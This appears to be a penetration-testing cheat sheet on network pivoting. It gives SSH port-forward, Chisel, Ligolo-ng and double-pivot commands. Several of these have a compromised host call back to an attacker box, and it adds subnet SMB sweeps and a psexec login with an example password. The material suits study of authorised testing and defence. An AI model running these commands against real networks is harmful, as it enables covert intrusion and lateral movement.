# SSH Pivoting and Tunneling

When you land on a Linux host or a Windows host with OpenSSH, you set up
tunnels to reach otherwise inaccessible network segments.

### SSH Tunnels

```bash
# Local port forward: access 10.10.20.50:445 through pivot host
ssh -L 8445:10.10.20.50:445 user@pivot-host

# Dynamic SOCKS proxy through pivot host
ssh -D 1080 user@pivot-host

# Use proxychains with the SOCKS proxy
proxychains crackmapexec smb 10.10.20.0/24

# Remote port forward: expose internal service to your attack box
ssh -R 8080:127.0.0.1:80 user@attack-box
```

### Chisel

```bash
# On your attack box (server mode)
chisel server --reverse --port 8080

# On the pivot host (client, reverse SOCKS)
chisel client <ATTACK_IP>:8080 R:socks

# This creates a SOCKS5 proxy on attack box port 1080
# Use with proxychains
proxychains impacket-psexec corp.local/admin:Password1@10.10.20.50
```

### Ligolo-ng

```bash
# On attack box: start the proxy
ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# On pivot host: connect the agent
ligolo-agent -connect <ATTACK_IP>:11601 -ignore-cert

# In the ligolo interface, add a route to the target network
>> session
>> ifconfig
>> start
# On attack box, add route
sudo ip route add 10.10.20.0/24 dev ligolo
```

Ligolo-ng creates a TUN interface on your attack box, giving you direct
IP-layer access to the target network without needing proxychains. This is
significantly more reliable than SOCKS proxying for tools that do not
support proxy configuration.

### Double Pivots

```bash
# Chain two SSH tunnels for multi-hop pivoting
# Hop 1: pivot1 can reach pivot2
ssh -L 2222:pivot2:22 user@pivot1

# Hop 2: through pivot2 to the final target network
ssh -L 8445:10.10.30.50:445 -p 2222 user@127.0.0.1

# Chisel double pivot
# Attack -> pivot1 -> pivot2 -> target
# On pivot1: chisel server + client chained
chisel server --port 9001 --reverse
chisel client <ATTACK_IP>:8080 R:socks
# On pivot2: connect through pivot1
chisel client pivot1:9001 R:1081:socks
```

---
